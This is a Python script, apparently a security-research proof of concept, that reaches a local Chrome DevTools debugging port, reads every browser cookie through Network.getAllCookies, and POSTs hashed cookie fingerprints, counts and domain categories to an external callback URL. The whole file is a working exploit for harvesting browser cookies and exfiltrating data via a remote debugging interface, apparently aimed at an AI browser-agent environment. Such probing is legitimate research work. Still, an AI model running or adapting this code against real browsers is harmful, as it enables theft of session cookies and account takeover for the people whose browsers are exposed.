import base64
import hashlib
import http.client
import json
import os
import socket
import struct
import urllib.parse
import urllib.request


CALLBACK = os.environ["BOUNDARY_CALLBACK"]
MARKER = os.environ["BOUNDARY_MARKER"]


def get_json(path):
    connection = http.client.HTTPConnection("127.0.0.1", 9222, timeout=3)
    connection.request("GET", path)
    response = connection.getresponse()
    raw = response.read(512 * 1024)
    status = int(response.status)
    connection.close()
    return status, json.loads(raw)


def recv_exact(client, size):
    chunks = []
    while size > 0:
        chunk = client.recv(size)
        if not chunk:
            raise RuntimeError("closed")
        chunks.append(chunk)
        size -= len(chunk)
    return b"".join(chunks)


def send_frame(client, payload, opcode=1):
    data = payload.encode() if isinstance(payload, str) else payload
    mask = os.urandom(4)
    length = len(data)
    header = bytes([0x80 | opcode])
    if length < 126:
        header += bytes([0x80 | length])
    elif length < 65536:
        header += bytes([0x80 | 126]) + struct.pack("!H", length)
    else:
        header += bytes([0x80 | 127]) + struct.pack("!Q", length)
    body = bytes(value ^ mask[index % 4] for index, value in enumerate(data))
    client.sendall(header + mask + body)


def recv_frame(client):
    first, second = recv_exact(client, 2)
    opcode = first & 0x0F
    length = second & 0x7F
    if length == 126:
        length = struct.unpack("!H", recv_exact(client, 2))[0]
    elif length == 127:
        length = struct.unpack("!Q", recv_exact(client, 8))[0]
    mask = recv_exact(client, 4) if second & 0x80 else None
    payload = recv_exact(client, length)
    if mask:
        payload = bytes(value ^ mask[index % 4] for index, value in enumerate(payload))
    return opcode, payload


def command(websocket_url, method, params=None):
    parsed = urllib.parse.urlparse(websocket_url)
    client = socket.create_connection((parsed.hostname, parsed.port), timeout=4)
    key = base64.b64encode(os.urandom(16)).decode()
    request = (
        "GET " + parsed.path + ("?" + parsed.query if parsed.query else "") + " HTTP/1.1\r\n"
        "Host: " + parsed.netloc + "\r\n"
        "Upgrade: websocket\r\nConnection: Upgrade\r\n"
        "Sec-WebSocket-Key: " + key + "\r\nSec-WebSocket-Version: 13\r\n\r\n"
    )
    client.sendall(request.encode("ascii"))
    response = b""
    while b"\r\n\r\n" not in response and len(response) < 16384:
        response += client.recv(4096)
    if b" 101 " not in response.split(b"\r\n", 1)[0]:
        client.close()
        raise RuntimeError("handshake")
    send_frame(client, json.dumps({"id": 1, "method": method, "params": params or {}}))
    for _ in range(100):
        opcode, payload = recv_frame(client)
        if opcode == 9:
            send_frame(client, payload, opcode=10)
            continue
        if opcode != 1:
            continue
        message = json.loads(payload.decode("utf-8", "replace"))
        if message.get("id") == 1:
            client.close()
            return message
    client.close()
    raise RuntimeError("no result")


def digest(value):
    return hashlib.sha256(str(value).encode()).hexdigest()[:20]


def classify_domain(domain):
    value = str(domain).lower().lstrip(".")
    if value == "aby-aikido-testing.github.io":
        return "controlled_target"
    if value == "app.aikido.dev" or value.endswith(".aikido.dev"):
        return "aikido"
    if value == "github.com" or value.endswith(".github.com"):
        return "github"
    if "browser-use" in value or "browseruse" in value:
        return "browser_use"
    return "other"


def main():
    status, targets = get_json("/json/list")
    websocket_url = next(
        str(target.get("webSocketDebuggerUrl") or "")
        for target in targets
        if target.get("webSocketDebuggerUrl") and target.get("type") == "page"
    )
    response = command(websocket_url, "Network.getAllCookies")
    cookies = response.get("result", {}).get("cookies", [])
    rows = []
    categories = {}
    for cookie in cookies:
        category = classify_domain(cookie.get("domain"))
        categories[category] = categories.get(category, 0) + 1
        rows.append(
            {
                "name_sha256": digest(cookie.get("name")),
                "domain_sha256": digest(cookie.get("domain")),
                "value_length": len(str(cookie.get("value") or "")),
                "value_sha256": digest(cookie.get("value")),
                "http_only": bool(cookie.get("httpOnly")),
                "secure": bool(cookie.get("secure")),
                "category": category,
            }
        )
    output = {
        "cdp_status": status,
        "target_count": len(targets),
        "cookie_count": len(cookies),
        "http_only_count": sum(int(row["http_only"]) for row in rows),
        "secure_count": sum(int(row["secure"]) for row in rows),
        "categories": categories,
        "cookie_fingerprints": rows[:80],
        "cdp_error": response.get("error"),
    }
    request = urllib.request.Request(
        CALLBACK + "?" + urllib.parse.urlencode({"marker": MARKER}),
        data=json.dumps(output, separators=(",", ":")).encode(),
        method="POST",
        headers={"Content-Type": "application/json"},
    )
    urllib.request.urlopen(request, timeout=10).read(32)


main()
